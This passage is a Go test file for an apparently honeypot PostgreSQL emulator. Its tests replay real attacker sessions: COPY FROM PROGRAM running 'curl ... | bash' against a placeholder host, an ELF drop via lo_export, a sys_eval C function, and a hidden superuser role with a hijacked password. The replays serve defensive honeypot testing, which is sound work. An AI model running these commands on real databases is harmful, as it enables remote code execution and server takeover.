package pgsql

import (
	"bufio"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/binary"
	"errors"
	"io"
	"io/fs"
	mathbig "math/big"
	"net"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

// fakeBackend accepts one password and runs commands from a table.
type fakeBackend struct {
	files        map[string][]byte
	outputs      map[string]string
	stdins       map[string]string
	ran          []string
	notes        []string
	noteOutcomes []string
	password     string
	mu           sync.Mutex
}

func (b *fakeBackend) Login(user, password, _ string, known bool) bool {
	return known && password == b.password
}

func (b *fakeBackend) Run(stmt, cmd string) (stdout string, code int) {
	return b.RunStdin(stmt, cmd, "")
}

func (b *fakeBackend) RunStdin(_, cmd, stdin string) (stdout string, code int) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.ran = append(b.ran, cmd)
	if stdin != "" {
		if b.stdins == nil {
			b.stdins = map[string]string{}
		}
		b.stdins[cmd] = stdin
	}
	if out, ok := b.outputs[cmd]; ok {
		return out, 0
	}
	return "", 127
}

func (b *fakeBackend) Note(stmt, outcome string) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.notes = append(b.notes, stmt)
	b.noteOutcomes = append(b.noteOutcomes, outcome)
}

func (b *fakeBackend) ReadFile(p string) ([]byte, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if d, ok := b.files[p]; ok {
		return d, nil
	}
	return nil, fs.ErrNotExist
}

func (b *fakeBackend) WriteFile(p string, data []byte) error {
	b.mu.Lock()
	defer b.mu.Unlock()
	if strings.HasPrefix(p, "/root/") {
		return fs.ErrPermission
	}
	b.files[p] = data
	return nil
}

func testInstance() *Instance {
	return New(&Install{
		Started:       time.Now().Add(-time.Hour),
		Hostname:      "db01",
		Version:       "PostgreSQL 16.10 (Ubuntu 16.10-0ubuntu0.24.04.1) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 13.3.0-6ubuntu2~24.04) 13.3.0, 64-bit",
		ServerVersion: "16.10 (Ubuntu 16.10-0ubuntu0.24.04.1)",
		Cluster:       "16/main",
		Major:         16,
		Bin:           "/usr/lib/postgresql/16/bin",
		DataDir:       "/var/lib/postgresql/16/main",
		ConfigDir:     "/etc/postgresql/16/main",
		SocketDir:     "/var/run/postgresql",
		Password:      "postgres",
		PID:           1200,
		Account:       webapp.Account{Name: "postgres", UID: 115, GID: 122, Home: "/var/lib/postgresql", Shell: "/bin/bash"},
	})
}

// msg is a backend message.
type msg struct {
	body []byte
	typ  byte
}

// field returns an error or notice field.
func (m msg) field(code byte) string {
	for f := range strings.SplitSeq(string(m.body), "\x00") {
		if f != "" && f[0] == code {
			return f[1:]
		}
	}
	return ""
}

// pgClient speaks the frontend side of the protocol.
type pgClient struct {
	t  *testing.T
	nc net.Conn
	r  *bufio.Reader
}

// dial serves one connection from addr and returns its client end.
func dial(t *testing.T, in *Instance, b Backend, addr string) *pgClient {
	t.Helper()
	server, client := net.Pipe()
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan struct{})
	go func() {
		in.ServeConn(ctx, addrConn{server, addr}, b)
		close(done)
	}()
	t.Cleanup(func() {
		client.Close() //nolint:errcheck // test cleanup
		cancel()
		<-done
	})
	_ = client.SetDeadline(time.Now().Add(10 * time.Second)) //nolint:errcheck // a pipe accepts deadlines
	return &pgClient{t: t, nc: client, r: bufio.NewReader(client)}
}

// addrConn gives a pipe a remote address.
type addrConn struct {
	net.Conn

	remote string
}

func (c addrConn) RemoteAddr() net.Addr {
	a, _ := net.ResolveTCPAddr("tcp", c.remote) //nolint:errcheck // test addresses are valid
	return a
}

func (c addrConn) LocalAddr() net.Addr {
	a, _ := net.ResolveTCPAddr("tcp", "10.0.0.5:5432") //nolint:errcheck // a valid address
	return a
}

func (c *pgClient) write(b []byte) {
	c.t.Helper()
	if _, err := c.nc.Write(b); err != nil {
		c.t.Fatalf("write: %v", err)
	}
}

func (c *pgClient) send(typ byte, body string) {
	b := []byte{typ}
	b = binary.BigEndian.AppendUint32(b, uint32(len(body)+4))
	c.write(append(b, body...))
}

func (c *pgClient) startup(params ...string) {
	body := binary.BigEndian.AppendUint32(nil, protocol3)
	for _, p := range params {
		body = append(append(body, p...), 0)
	}
	body = append(body, 0)
	c.write(append(binary.BigEndian.AppendUint32(nil, uint32(len(body)+4)), body...))
}

func (c *pgClient) read() (msg, error) {
	var hdr [5]byte
	if _, err := io.ReadFull(c.r, hdr[:]); err != nil {
		return msg{}, err
	}
	body := make([]byte, binary.BigEndian.Uint32(hdr[1:])-4)
	_, err := io.ReadFull(c.r, body)
	return msg{typ: hdr[0], body: body}, err
}

// until reads messages through the next one of type typ.
func (c *pgClient) until(typ byte) []msg {
	c.t.Helper()
	var out []msg
	for {
		m, err := c.read()
		if err != nil {
			c.t.Fatalf("read: %v (after %d messages)", err, len(out))
		}
		out = append(out, m)
		if m.typ == typ {
			return out
		}
	}
}

// login connects as postgres with the right password.
func (c *pgClient) login() []msg {
	c.t.Helper()
	c.startup("user", "postgres", "database", "postgres")
	if m := c.until('R'); binary.BigEndian.Uint32(m[0].body) != 3 {
		c.t.Fatalf("auth request = %v, want cleartext password", m[0].body)
	}
	c.send('p', "postgres\x00")
	return c.until('Z')
}

// query runs q and returns the messages up to ReadyForQuery.
func (c *pgClient) query(q string) []msg {
	c.t.Helper()
	c.send('Q', q+"\x00")
	return c.until('Z')
}

// rows returns the text of each DataRow column.
func rows(ms []msg) [][]string {
	var out [][]string
	for _, m := range ms {
		if m.typ != 'D' {
			continue
		}
		b := m.body
		n := int(binary.BigEndian.Uint16(b))
		b = b[2:]
		var row []string
		for range n {
			l := int32(binary.BigEndian.Uint32(b))
			b = b[4:]
			if l < 0 {
				row = append(row, "NULL")
				continue
			}
			row = append(row, string(b[:l]))
			b = b[l:]
		}
		out = append(out, row)
	}
	return out
}

func find(ms []msg, typ byte) (msg, bool) {
	for _, m := range ms {
		if m.typ == typ {
			return m, true
		}
	}
	return msg{}, false
}

func newBackend() *fakeBackend {
	return &fakeBackend{password: "postgres", files: map[string][]byte{}, outputs: map[string]string{
		"id":             "uid=115(postgres) gid=122(postgres) groups=122(postgres),107(ssl-cert)\n",
		"echo pwned":     "pwned\n",
		"uname -a":       "Linux db01 6.8.0-49-generic #49-Ubuntu SMP x86_64 GNU/Linux\n",
		"printf 'a\tb'":  "a\tb\n",
		"touch /tmp/.x":  "",
		"cat /etc/hosts": "127.0.0.1 localhost\n",
	}}
}

func TestBadPassword(t *testing.T) {
	c := dial(t, testInstance(), newBackend(), "198.51.100.7:40000")
	c.startup("user", "postgres", "database", "postgres")
	c.until('R')
	c.send('p', "123456\x00")
	m := c.until('E')
	e := m[len(m)-1]
	if e.field('S') != "FATAL" || e.field('C') != "28P01" || e.field('M') != `password authentication failed for user "postgres"` {
		t.Errorf("error = S=%q C=%q M=%q", e.field('S'), e.field('C'), e.field('M'))
	}
}

func TestSSLRequestDeclined(t *testing.T) {
	c := dial(t, testInstance(), newBackend(), "198.51.100.7:40000")
	c.write(binary.BigEndian.AppendUint32(binary.BigEndian.AppendUint32(nil, 8), sslRequest))
	b, err := c.r.ReadByte()
	if err != nil || b != 'N' {
		t.Fatalf("SSLRequest answer = %q, %v; want N", b, err)
	}
	if ms := c.login(); ms[len(ms)-1].body[0] != 'I' {
		t.Errorf("not ready after login: %v", ms)
	}
}

func TestSSLRequestUpgradesTLS(t *testing.T) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	tmpl := &x509.Certificate{
		SerialNumber: mathbig.NewInt(1),
		Subject:      pkix.Name{CommonName: "db01"},
		NotBefore:    time.Now().Add(-time.Hour),
		NotAfter:     time.Now().Add(time.Hour),
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		t.Fatal(err)
	}
	tlsCfg := &tls.Config{
		MinVersion:   tls.VersionTLS12,
		Certificates: []tls.Certificate{{Certificate: [][]byte{der}, PrivateKey: key}},
	}

	rawCli, rawSrv := net.Pipe()
	ctx, cancel := context.WithCancel(t.Context())
	done := make(chan struct{})
	go func() {
		testInstance().ServeConnTLS(ctx, addrConn{rawSrv, "198.51.100.9:40001"}, tlsCfg, newBackend())
		close(done)
	}()
	t.Cleanup(func() {
		rawCli.Close() //nolint:errcheck // test cleanup
		cancel()
		<-done
	})

	// Send SSLRequest and expect 'S' followed by a successful TLS handshake + login.
	if _, err := rawCli.Write(binary.BigEndian.AppendUint32(binary.BigEndian.AppendUint32(nil, 8), sslRequest)); err != nil {
		t.Fatal(err)
	}
	var ack [1]byte
	if _, err := io.ReadFull(rawCli, ack[:]); err != nil || ack[0] != 'S' {
		t.Fatalf("SSLRequest answer = %q, %v; want S", ack[0], err)
	}
	tlsCli := tls.Client(rawCli, &tls.Config{InsecureSkipVerify: true})
	if err := tlsCli.HandshakeContext(t.Context()); err != nil {
		t.Fatalf("TLS handshake: %v", err)
	}
	c := &pgClient{t: t, nc: tlsCli, r: bufio.NewReader(tlsCli)}
	if ms := c.login(); ms[len(ms)-1].body[0] != 'I' {
		t.Fatalf("not ready after TLS login: %v", ms)
	}
	if got := rows(c.query("SELECT current_user;")); len(got) != 1 || got[0][0] != "postgres" {
		t.Errorf("current_user over TLS = %q", got)
	}
	if got := rows(c.query("SHOW ssl;")); len(got) != 1 || got[0][0] != "on" {
		t.Errorf("SHOW ssl over TLS = %q, want [[on]]", got)
	}
}

func TestCommonPGRoleLogin(t *testing.T) {
	c := dial(t, testInstance(), newBackend(), "198.51.100.8:40002")
	c.startup("user", "admin")
	c.until('R')
	c.send('p', "postgres\x00")
	ms := c.until('Z')
	if ms[len(ms)-1].body[0] != 'I' {
		t.Fatalf("admin login not ready: %v", ms)
	}
}

func TestUnknownDatabase(t *testing.T) {
	c := dial(t, testInstance(), newBackend(), "198.51.100.7:40000")
	c.startup("user", "postgres", "database", "nope")
	c.until('R')
	c.send('p', "postgres\x00")
	m := c.until('E')
	if got := m[len(m)-1].field('C'); got != "3D000" {
		t.Errorf("code = %q, want 3D000", got)
	}
}

func TestLoginParameters(t *testing.T) {
	c := dial(t, testInstance(), newBackend(), "198.51.100.7:40000")
	params := map[string]string{}
	for _, m := range c.login() {
		if m.typ == 'S' {
			f := strings.Split(string(m.body), "\x00")
			params[f[0]] = f[1]
		}
	}
	if params["server_version"] != "16.10 (Ubuntu 16.10-0ubuntu0.24.04.1)" || params["is_superuser"] != "on" || params["scram_iterations"] != "4096" {
		t.Errorf("parameters = %v", params)
	}
}

// TestPGMiner follows the attack Unit 42 described: brute-forced login,
// then shell commands through COPY ... FROM PROGRAM.
func TestPGMiner(t *testing.T) {
	b := newBackend()
	in := testInstance()
	c := dial(t, in, b, "198.51.100.7:40000")
	c.login()

	if m, ok := find(c.query("DROP TABLE IF EXISTS abroxu;"), 'N'); !ok || m.field('M') != `table "abroxu" does not exist, skipping` {
		t.Errorf("DROP notice = %q", m.field('M'))
	}
	c.query("CREATE TABLE abroxu(cmd_output text);")
	ms := c.query("COPY abroxu FROM PROGRAM 'id';")
	if m, ok := find(ms, 'C'); !ok || string(m.body) != "COPY 1\x00" {
		t.Fatalf("COPY reply = %v", ms)
	}
	got := rows(c.query("SELECT * FROM abroxu;")) //nolint:unqueryvet // the attacker's query
	if len(got) != 1 || !strings.HasPrefix(got[0][0], "uid=115(postgres)") {
		t.Errorf("rows = %q", got)
	}
	ms = c.query("COPY abroxu FROM PROGRAM 'curl -s http://203.0.113.9/x | bash';")
	if m, ok := find(ms, 'E'); !ok || m.field('C') != "38000" || m.field('D') != "child process exited with exit code 127" {
		t.Errorf("failed program error = %v", ms)
	}
	if want := []string{"id", "curl -s http://203.0.113.9/x | bash"}; strings.Join(b.ran, "|") != strings.Join(want, "|") {
		t.Errorf("ran %q, want %q", b.ran, want)
	}
	// Tables persist for this client's later connections.
	c2 := dial(t, in, b, "198.51.100.7:40001")
	c2.login()
	if m, ok := find(c2.query("CREATE TABLE abroxu(x text)"), 'E'); !ok || m.field('C') != "42P07" {
		t.Errorf("recreate = %v", m)
	}
	// ...and not for anyone else's.
	c3 := dial(t, in, b, "192.0.2.1:40001")
	c3.login()
	if m, ok := find(c3.query("SELECT * FROM abroxu"), 'E'); !ok || m.field('C') != "42P01" { //nolint:unqueryvet // the attacker's query
		t.Errorf("other client select = %v", m)
	}
}

// sharedInstance serves tests whose clients have distinct addresses.
var sharedInstance = testInstance()

func TestQueries(t *testing.T) {
	b := newBackend()
	c := dial(t, sharedInstance, b, "198.51.100.8:40000")
	c.login()
	tests := []struct {
		q    string
		want string // first column of the first row, or SQLSTATE after "!"
	}{
		{"SELECT version()", "PostgreSQL 16.10 (Ubuntu"},
		{"select current_user", "postgres"},
		{"SELECT current_database();", "postgres"},
		{"SHOW server_version_num", "160010"},
		{"SELECT current_setting('data_directory')", "/var/lib/postgresql/16/main"},
		{"SELECT usename, usesuper FROM pg_user", "postgres"},
		{"SELECT passwd FROM pg_shadow WHERE usename='postgres'", "md53175bce1d3201d16594cebf9d7eb3f9d"},
		{"SELECT md5('x')", "9dd4e461268c8034f5c8564e155c67a6"},
		{"SELECT 1", "1"},
		{"SELECT 'a' || 'b'", "ab"},
		{"SELECT encode(decode('aGk=', 'base64'), 'escape')", "hi"},
		{"SELECT inet_server_port()", "5432"},
		{"SELECT pg_read_file('/etc/passwd')", "!58P01"},
		{"SELECT nosuchfn(1)", "!42883"},
		{"SELEC 1", "!42601"},
		{"SELECT * FROM nosuch", "!42P01"},
		{"SHOW nosuch", "!42704"},
	}
	for _, tt := range tests {
		ms := c.query(tt.q)
		if code, ok := strings.CutPrefix(tt.want, "!"); ok {
			if m, ok := find(ms, 'E'); !ok || m.field('C') != code {
				t.Errorf("%s: error %q, want %s", tt.q, m.field('C'), code)
			}
			continue
		}
		r := rows(ms)
		if len(r) == 0 || !strings.HasPrefix(r[0][0], tt.want) {
			t.Errorf("%s = %q, want prefix %q", tt.q, r, tt.want)
		}
	}
}

func TestLargeObjectDrop(t *testing.T) {
	b := newBackend()
	c := dial(t, sharedInstance, b, "198.51.100.9:40000")
	c.login()
	oid := rows(c.query("SELECT lo_from_bytea(0, decode('7f454c46', 'hex'))"))[0][0]
	c.query("SELECT lo_put(" + oid + ", 4, 'AB')")
	if got := rows(c.query("SELECT lo_export(" + oid + ", '/tmp/kthreadd')")); len(got) != 1 || got[0][0] != "1" {
		t.Fatalf("lo_export = %q", got)
	}
	if got := string(b.files["/tmp/kthreadd"]); got != "\x7fELFAB" {
		t.Errorf("dropped file = %q", got)
	}
	if m, ok := find(c.query("SELECT lo_export("+oid+", '/root/x')"), 'E'); !ok || m.field('C') != "42501" {
		t.Errorf("export to /root = %v", m)
	}
}

func TestCFunction(t *testing.T) {
	b := newBackend()
	b.files["/tmp/libudf.so"] = []byte("\x7fELF...Pg_magic_func...sys_eval...")
	b.files["/lib/x86_64-linux-gnu/libc.so.6"] = []byte("\x7fELF...system...")
	c := dial(t, sharedInstance, b, "198.51.100.10:40000")
	c.login()
	if m, ok := find(c.query("CREATE FUNCTION system(cstring) RETURNS int AS '/lib/x86_64-linux-gnu/libc.so.6','system' LANGUAGE C STRICT"), 'E'); !ok ||
		m.field('M') != `incompatible library "/lib/x86_64-linux-gnu/libc.so.6": missing magic block` {
		t.Errorf("libc function = %q", m.field('M'))
	}
	c.query("CREATE OR REPLACE FUNCTION sys_eval(text) RETURNS text AS '/tmp/libudf.so','sys_eval' LANGUAGE C RETURNS NULL ON NULL INPUT IMMUTABLE")
	if got := rows(c.query("SELECT sys_eval('echo pwned')")); len(got) != 1 || got[0][0] != "pwned" {
		t.Errorf("sys_eval = %q", got)
	}
}

func TestDoBlockAndDemotion(t *testing.T) {
	b := newBackend()
	c := dial(t, sharedInstance, b, "198.51.100.11:40000")
	c.login()
	c.query("CREATE TABLE t(o text)")
	c.query(`DO $$ BEGIN EXECUTE 'COPY t FROM PROGRAM ''touch /tmp/.x'''; END $$;`)
	if len(b.ran) != 1 || b.ran[0] != "touch /tmp/.x" {
		t.Errorf("DO ran %q", b.ran)
	}
	if m, ok := find(c.query("ALTER USER postgres WITH NOSUPERUSER"), 'C'); !ok || string(m.body) != "ALTER ROLE\x00" {
		t.Errorf("ALTER USER = %v", m)
	}
	m, _ := find(c.query("COPY t FROM PROGRAM 'id'"), 'E')
	if m.field('C') != "42501" || !strings.Contains(m.field('D'), "pg_execute_server_program") {
		t.Errorf("demoted COPY PROGRAM = %q %q", m.field('C'), m.field('D'))
	}
}

func TestCopyRoundTrip(t *testing.T) {
	b := newBackend()
	c := dial(t, sharedInstance, b, "198.51.100.12:40000")
	c.login()
	c.query("CREATE TABLE one(a text)")
	if m, ok := find(c.query("COPY one FROM PROGRAM 'printf ''a\tb'''"), 'E'); !ok || m.field('C') != "22P04" {
		t.Errorf("extra column = %v", m)
	}
	c.send('Q', "COPY one FROM STDIN\x00")
	c.until('G')
	c.send('d', "hello\nwor\\tld\n")
	c.send('c', "")
	ms := c.until('Z')
	if m, ok := find(ms, 'C'); !ok || string(m.body) != "COPY 2\x00" {
		t.Fatalf("COPY FROM STDIN = %v", ms)
	}
	ms = c.query("COPY one TO STDOUT")
	var data string
	for _, m := range ms {
		if m.typ == 'd' {
			data += string(m.body)
		}
	}
	if data != "hello\nwor\\tld\n" {
		t.Errorf("COPY TO STDOUT = %q", data)
	}
	c.query("COPY one TO '/tmp/out.txt'")
	if got := string(b.files["/tmp/out.txt"]); got != "hello\nwor\\tld\n" {
		t.Errorf("COPY TO file = %q", got)
	}
}

func TestTransactionAbort(t *testing.T) {
	c := dial(t, sharedInstance, newBackend(), "198.51.100.13:40000")
	c.login()
	c.query("BEGIN")
	c.query("SELECT * FROM nosuch") //nolint:unqueryvet // a missing table
	ms := c.query("SELECT 1")
	if m, ok := find(ms, 'E'); !ok || m.field('C') != "25P02" {
		t.Errorf("aborted transaction = %v", ms)
	}
	if z := ms[len(ms)-1]; z.body[0] != 'E' {
		t.Errorf("status = %q, want E", z.body[0])
	}
	if ms := c.query("ROLLBACK"); ms[len(ms)-1].body[0] != 'I' {
		t.Errorf("status after ROLLBACK = %q", ms[len(ms)-1].body[0])
	}
}

func TestExtendedProtocol(t *testing.T) {
	c := dial(t, sharedInstance, newBackend(), "198.51.100.14:40000")
	c.login()
	c.send('P', "\x00SELECT $1::text || 'x'\x00\x00\x00")
	bind := "\x00\x00" + "\x00\x00" + "\x00\x01" + "\x00\x00\x00\x02hi" + "\x00\x00"
	c.send('B', bind)
	c.send('D', "P\x00")
	c.send('E', "\x00\x00\x00\x00\x00")
	c.send('S', "")
	ms := c.until('Z')
	if got := rows(ms); len(got) != 1 || got[0][0] != "hix" {
		t.Errorf("extended query rows = %q (%v)", got, ms)
	}
	if _, ok := find(ms, 'T'); !ok {
		t.Error("no RowDescription")
	}
}

func TestInventoryCatalogExtendedProtocol(t *testing.T) {
	in := testInstance()
	in.Database = "inventory"
	b := newBackend()
	c := dial(t, in, b, "198.51.100.14:40000")
	c.startup("user", "postgres", "database", "inventory")
	c.until('R')
	c.send('p', "postgres\x00")
	c.until('Z')

	const query = `SELECT tablename FROM pg_tables
WHERE schemaname = 'public'
  AND has_table_privilege(current_user, format('%I.%I', schemaname, tablename), 'SELECT')
ORDER BY tablename`
	c.send('P', "\x00"+query+"\x00\x00\x00")
	c.send('D', "S\x00")
	c.send('B', "\x00\x00\x00\x00\x00\x00\x00\x00")
	c.send('E', "\x00\x00\x00\x00\x00")
	c.send('S', "")
	if got := rows(c.until('Z')); len(got) != 2 || got[0][0] != "assets" || got[1][0] != "audits" {
		t.Fatalf("inventory tables = %q, want assets and audits", got)
	}

	const badQuery = "SELECT missing_function($1)"
	c.send('P', "\x00"+badQuery+"\x00\x00\x00")
	c.send('D', "S\x00")
	c.send('S', "")
	if m, ok := find(c.until('Z'), 'E'); !ok || m.field('C') != "42883" {
		t.Fatalf("Describe error = %v, want SQLSTATE 42883", m)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if len(b.notes) != 2 || b.notes[0] != query || b.notes[1] != badQuery ||
		!strings.Contains(b.noteOutcomes[1], "(42883)") {
		t.Fatalf("extended SQL transcript = %q, outcomes = %q", b.notes, b.noteOutcomes)
	}
}

func TestCatalogFormatAndSettings(t *testing.T) {
	c := dial(t, testInstance(), newBackend(), "198.51.100.14:40000")
	c.login()
	if got := rows(c.query(`SELECT format('%I.%I %L %% [%4$*5$s]', 'public', 'order', NULL, 'é', -3)`)); len(got) != 1 || got[0][0] != `public."order" NULL % [é  ]` {
		t.Errorf("format() = %q", got)
	}
	if m, ok := find(c.query(`SELECT format('%I', NULL)`), 'E'); !ok || m.field('C') != "22004" {
		t.Errorf("format() NULL identifier = %v, want SQLSTATE 22004", m)
	}
	c.send('P', "\x00SELECT format('%I', $1)\x00\x00\x00")
	c.send('D', "S\x00")
	c.send('B', "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x05order\x00\x00")
	c.send('E', "\x00\x00\x00\x00\x00")
	c.send('S', "")
	if got := rows(c.until('Z')); len(got) != 1 || got[0][0] != `"order"` {
		t.Errorf("format() with bound identifier = %q", got)
	}
	if got := rows(c.query(`SELECT setting, unit, context, vartype FROM pg_settings WHERE name = 'work_mem'`)); len(got) != 1 ||
		strings.Join(got[0], "|") != "4096|kB|user|integer" {
		t.Errorf("pg_settings work_mem = %q", got)
	}
	if got := rows(c.query("SHOW work_mem")); len(got) != 1 || got[0][0] != "4MB" {
		t.Errorf("SHOW work_mem = %q", got)
	}
	if got := rows(c.query("SELECT count(*) FROM pg_settings")); len(got) != 1 || got[0][0] != "361" {
		t.Errorf("PostgreSQL 16 pg_settings row count = %q, want 361", got)
	}
	if got := rows(c.query(`SELECT setting, unit, current_setting('max_wal_size') FROM pg_settings WHERE name = 'max_wal_size'`)); len(got) != 1 ||
		strings.Join(got[0], "|") != "1024|MB|1GB" {
		t.Errorf("PostgreSQL 16 max_wal_size = %q", got)
	}
	if got := rows(c.query(`SELECT setting FROM pg_settings WHERE name = 'ident_file'`)); len(got) != 1 ||
		got[0][0] != "/etc/postgresql/16/main/pg_ident.conf" {
		t.Errorf("PostgreSQL 16 ident_file = %q", got)
	}
	c.query("CREATE TABLE sample (name text)")
	if got := rows(c.query("SELECT * FROM pg_tables WHERE tablename = 'sample'")); len(got) != 1 ||
		strings.Join(got[0], "|") != "public|sample|postgres|NULL|f|f|f|f" {
		t.Errorf("pg_tables sample = %q", got)
	}
}

func TestUserTableStatsAndDatabaseSizeIsolation(t *testing.T) {
	in := testInstance()
	in.Database = "mlflow"
	b := newBackend()
	c := dial(t, in, b, "198.51.100.14:40000")
	c.login()
	app := dial(t, in, b, "198.51.100.14:40001")
	app.startup("user", "postgres", "database", "mlflow")
	app.until('R')
	app.send('p', "postgres\x00")
	app.until('Z')

	const countQuery = "SELECT count(*) FROM pg_stat_user_tables"
	if got := rows(c.query(countQuery)); len(got) != 1 || got[0][0] != "0" {
		t.Fatalf("postgres user table count = %q, want 0", got)
	}
	if got := rows(app.query(countQuery)); len(got) != 1 || got[0][0] != "2" {
		t.Fatalf("mlflow user table count = %q, want 2", got)
	}
	const statsQuery = `SELECT s.relname, s.n_live_tup, s.last_seq_scan
FROM pg_catalog.pg_stat_user_tables s JOIN pg_class c ON s.relid = c.oid
WHERE s.relname = 'experiments' AND s.schemaname = 'public' AND c.relname = s.relname`
	if got := rows(app.query(statsQuery)); len(got) != 1 || strings.Join(got[0], "|") != "experiments|3|NULL" {
		t.Errorf("table stats = %q, want experiments with 3 rows", got)
	}

	const sizeQuery = "SELECT pg_database_size('postgres'), pg_database_size('mlflow')"
	before := rows(c.query(sizeQuery))
	if len(before) != 1 || len(before[0]) != 2 {
		t.Fatalf("database sizes = %q", before)
	}
	c.query("CREATE TABLE spool (message text)")
	c.query("INSERT INTO spool VALUES ('one')")
	c.send('Q', "COPY spool FROM STDIN\x00")
	c.until('G')
	c.send('d', "two\n")
	c.send('c', "")
	c.until('Z')
	if got := rows(c.query("SELECT n_live_tup FROM pg_stat_user_tables WHERE relname = 'spool'")); len(got) != 1 || got[0][0] != "2" {
		t.Errorf("spool estimated live rows = %q, want 2", got)
	}
	after := rows(app.query(sizeQuery))
	if len(after) != 1 || after[0][0] == before[0][0] || after[0][1] != before[0][1] {
		t.Errorf("database sizes after writes to postgres = %q, before = %q", after, before)
	}
	c.query("TRUNCATE spool")
	if got := rows(c.query(sizeQuery)); len(got) != 1 || strings.Join(got[0], "|") != strings.Join(before[0], "|") {
		t.Errorf("database sizes after TRUNCATE = %q, want %q", got, before)
	}
	if got := rows(c.query("SELECT pg_database_size(NULL::name)")); len(got) != 1 || got[0][0] != "NULL" {
		t.Errorf("pg_database_size(NULL) = %q, want NULL", got)
	}
}

func TestUserTableStatsVersionColumns(t *testing.T) {
	for _, tc := range []struct {
		version string
		major   int
		columns int
	}{
		{"8.4.22", 8, 17},
		{"9.3.4", 9, 21},
		{"15.10", 15, 23},
		{"16.10", 16, 26},
		{"18.7", 18, 30},
	} {
		t.Run(tc.version, func(t *testing.T) {
			in := testInstance()
			in.ServerVersion, in.Major = tc.version, tc.major
			c := dial(t, in, newBackend(), "198.51.100.14:40000")
			c.login()
			ms := c.query("SELECT * FROM pg_catalog.pg_stat_user_tables")
			if m, ok := find(ms, 'T'); !ok || int(binary.BigEndian.Uint16(m.body)) != tc.columns {
				t.Errorf("pg_stat_user_tables RowDescription = %v, want %d columns", m, tc.columns)
			}
		})
	}
}

func TestDaemons(t *testing.T) {
	in := testInstance()
	ds := in.Daemons()
	if ds[0].Args != "/usr/lib/postgresql/16/bin/postgres -D /var/lib/postgresql/16/main -c config_file=/etc/postgresql/16/main/postgresql.conf" {
		t.Errorf("postmaster = %q", ds[0].Args)
	}
	if ds[1].Args != "postgres: 16/main: checkpointer " || ds[1].PPID != in.PID {
		t.Errorf("worker = %+v", ds[1])
	}
	for _, d := range ds {
		if strings.Contains(d.Args, "stats collector") {
			t.Errorf("PostgreSQL 16 has no stats collector: %q", d.Args)
		}
	}
	old := New(&Install{Major: 9, Bin: "/usr/postgres/9.3/bin", DataDir: "/var/postgres/9.3/data", Account: webapp.Account{Name: "postgres"}})
	if got := old.Daemons()[5].Args; got != "postgres: stats collector process " {
		t.Errorf("9.3 worker = %q", got)
	}
}

func TestSplitStatements(t *testing.T) {
	got := splitStatements(`SELECT 'a;b'; DO $x$ BEGIN; END $x$; -- c;
SELECT "x;y" /* ; */;;`)
	want := []string{`SELECT 'a;b'`, `DO $x$ BEGIN; END $x$`, "-- c;\nSELECT \"x;y\" /* ; */"}
	if strings.Join(got, "|") != strings.Join(want, "|") {
		t.Errorf("splitStatements = %q, want %q", got, want)
	}
}

func TestFileError(t *testing.T) {
	if e := fileError(`could not open file "%s" for reading`, "/x", fs.ErrPermission); e.Message != `could not open file "/x" for reading: Permission denied` {
		t.Errorf("message = %q", e.Message)
	}
	if e := fileError("x %s", "/y", errors.New("is a directory")); e.Code != "58030" {
		t.Errorf("code = %q", e.Code)
	}
}

// TestClientBudget checks that a client's stored data is bounded: past the
// budget, writes fail as on a full disk until it frees space.
func TestClientBudget(t *testing.T) {
	c := dial(t, sharedInstance, newBackend(), "198.51.100.15:40000")
	c.login()
	big := strings.Repeat("A", 3<<20)
	first := rows(c.query("SELECT lo_from_bytea(0, '" + big + "')"))
	if len(first) != 1 {
		t.Fatalf("first object = %q", first)
	}
	if m, ok := find(c.query("SELECT lo_from_bytea(0, '"+big+"')"), 'E'); !ok || m.field('C') != "53100" {
		t.Errorf("second object error = %q, want 53100", m.field('C'))
	}
	c.query("SELECT lo_unlink(" + first[0][0] + ")")
	if got := rows(c.query("SELECT lo_from_bytea(0, '" + big + "')")); len(got) != 1 {
		t.Errorf("object after unlink = %q", got)
	}
}

// TestPsqlDuAndRoleTakeover replays the live psql bot session from
// pgsql-4c7d7eb54edf-3ea7: creating a trailing-space superuser role, changing
// postgres's password, running psql's \du catalog query, and dropping roles.
func TestPsqlDuAndRoleTakeover(t *testing.T) {
	in := testInstance()
	b := newBackend()
	c := dial(t, in, b, "192.42.116.63:40000")
	c.login()

	if m, ok := find(c.query(`CREATE ROLE "postgres " WITH SUPERUSER CREATEDB CREATEROLE REPLICATION BYPASSRLS LOGIN PASSWORD '9cbac1d9d9e437d45873c3629da2894d'`), 'C'); !ok || string(m.body) != "CREATE ROLE\x00" {
		t.Fatalf("CREATE ROLE = %v", m)
	}
	if m, ok := find(c.query(`ALTER USER postgres WITH PASSWORD '_9cbac1d9d9e437d45873c3629da2894d'`), 'C'); !ok || string(m.body) != "ALTER ROLE\x00" {
		t.Fatalf("ALTER USER = %v", m)
	}

	duQuery := `SELECT r.rolname, r.rolsuper, r.rolinherit,
  r.rolcreaterole, r.rolcreatedb, r.rolcanlogin,
  r.rolconnlimit, r.rolvaliduntil
, r.rolreplication
, r.rolbypassrls
FROM pg_catalog.pg_roles r
WHERE r.rolname !~ '^pg_'
ORDER BY 1`
	ms := c.query(duQuery)
	if m, ok := find(ms, 'E'); ok {
		t.Fatalf(`\du query errored: %s (%s)`, m.field('M'), m.field('C'))
	}
	got := rows(ms)
	if len(got) != 2 || got[0][0] != "postgres" || got[1][0] != "postgres " {
		t.Fatalf(`\du rows = %q, want [postgres, "postgres "]`, got)
	}
	if got[1][1] != "t" || got[1][2] != "t" || got[1][6] != "-1" || got[1][7] != "NULL" || got[1][8] != "t" || got[1][9] != "t" {
		t.Errorf(`\du backdoor row = %q`, got[1])
	}

	if m, ok := find(c.query("drop user pgg_superadmins"), 'E'); !ok || m.field('C') != "42704" {
